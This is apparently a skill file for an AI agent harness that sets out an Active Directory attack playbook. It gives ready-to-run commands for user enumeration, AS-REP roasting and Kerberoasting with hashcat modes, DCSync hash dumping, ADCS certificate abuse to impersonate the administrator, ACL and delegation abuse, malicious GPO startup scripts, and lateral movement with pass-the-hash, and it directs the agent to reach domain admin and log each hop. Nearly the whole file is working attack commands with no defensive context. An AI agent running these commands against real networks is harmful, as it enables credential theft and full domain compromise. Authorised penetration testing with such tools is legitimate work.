---
name: active-directory
description: AD attack: Kerberoast, AS-REP, DCSync, ADCS, ACL
---

# Active Directory attack

## Enumerate (any domain user)

- `bloodhound-python -u user -p pass -d DOMAIN -ns <dc> -c All`, import
  into BloodHound; or `PowerView`: `Get-NetUser`, `Get-NetGroup`,
  `Get-NetComputer`, `Find-LocalAdminAccess`.
- Users without preauth: `GetNPUsers.py DOMAIN/ -dc-ip <dc> -usersfile
  users.txt -format hashcat` -> crack with hashcat -m 18200.

## Kerberoast

- `GetUserSPNs.py DOMAIN/user:pass -dc-ip <dc> -request` -> hashcat
  `-m 13100`. Crack the service account; try it everywhere.

## Escalate to domain admin

- DCSync (needs Replicating Directory Changes): `secretsdump.py
  DOMAIN/user:pass@<dc> -just-dc-ntlm`.
- ADCS: `certipy find -u user -p pass -dc-ip <dc> -vulnerable`; ESC1
  (enrollee supplies subject) -> `certipy req ... -template <t> -upn
  administrator@domain` then `certipy auth -pfx admin.pfx` -> TGT.
- ACL edges from BloodHound: GenericAll/WriteDACL/WriteOwner on a group
  or user -> `Add-DomainObjectAcl`, `Set-DomainUserPassword`.
- Delegation: unconstrained (add `TRUSTED_FOR_DELEGATION` computer ->
  `Rubeus monitor /interval:1` / `krbrelayx`), constrained (S4U2Self ->
  `getST.py`), RBCD (write `msDS-AllowedToActOnBehalfOfOtherIdentity`).
- GPO: writable GPO linked to an OU -> push a startup script.

## Lateral

- `impacket-psexec`, `wmiexec.py`, `evil-winrm -i <host> -u user -p pass`,
  pass-the-hash `-hashes :<ntlm>`.

## Output

The path (user -> edge -> DA) and the command that proved each hop.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Writes inside the workspace run directly; writes outside it and to engine-
  owned files ask first.
- Done means the Output section above is filled from real command output, not
  summarised.
